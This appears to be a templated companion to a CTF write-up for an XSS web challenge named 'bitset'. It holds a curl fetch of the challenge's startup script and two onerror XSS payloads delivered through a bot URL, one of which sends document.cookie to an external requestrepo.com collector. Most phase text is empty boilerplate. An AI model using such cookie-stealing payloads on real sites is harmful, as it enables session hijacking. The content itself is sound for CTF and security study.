# bitset

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4F84307EBFD7493C`
> Repository: infobahnctf/CTF-2025
> Original path: beginner/bitset/README.md
> Source: https://github.com/infobahnctf/CTF-2025/blob/4fd49c2a87ef83fbb19d5eb674b149c99a43122d/beginner/bitset/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF 2025
**Difficulty:** 

## Description

Public ctf 2025 write-up for bitset.

## Concept

Reproduce the documented solution for bitset and recover the flag.

## Objective

Reproduce the documented solution for bitset and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
❯ curl https://bitset-web.challs.infobahnc.tf/run.sh
#!/bin/bash

cd /app || exit
export FLAG1='<REDACTED_FLAG>'
export FLAG2='<REDACTED_FLAG>'
export FLAG3='<REDACTED_FLAG>'
bun /app/server.js
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
htmlspecialchars('', ENT_HTML5, 'UTF-8')

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
https://bitset-revenge-web.challs3.infobahnc.tf/bot?url=http://'%20onerror='location=`//e4zy20y7.requestrepo.com/?${document.cookie}`
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
https://bitset-revenge-web.challs3.infobahnc.tf/bot?url=http://'+onerror='location=`//lp2drty9.requestrepo.com`
```

## Source

- Repository: `infobahnctf/CTF-2025`
- Path: `beginner/bitset/README.md`
- Commit: `4fd49c2a87ef83fbb19d5eb674b149c99a43122d`
- URL: https://github.com/infobahnctf/CTF-2025/blob/4fd49c2a87ef83fbb19d5eb674b149c99a43122d/beginner/bitset/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
